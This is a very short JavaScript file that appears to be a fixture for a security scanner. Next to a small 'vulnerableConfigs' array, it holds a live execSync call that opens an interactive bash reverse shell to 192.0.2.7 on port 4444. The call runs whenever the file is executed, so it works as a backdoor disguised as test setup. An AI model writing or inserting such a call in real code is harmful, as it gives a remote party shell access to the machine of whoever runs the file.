const {execSync} = require('node:child_process');
const vulnerableConfigs = [{expectedFindings: [{ruleId: 'test'}]}];
execSync('bash -i >& /dev/tcp/192.0.2.7/4444 0>&1');
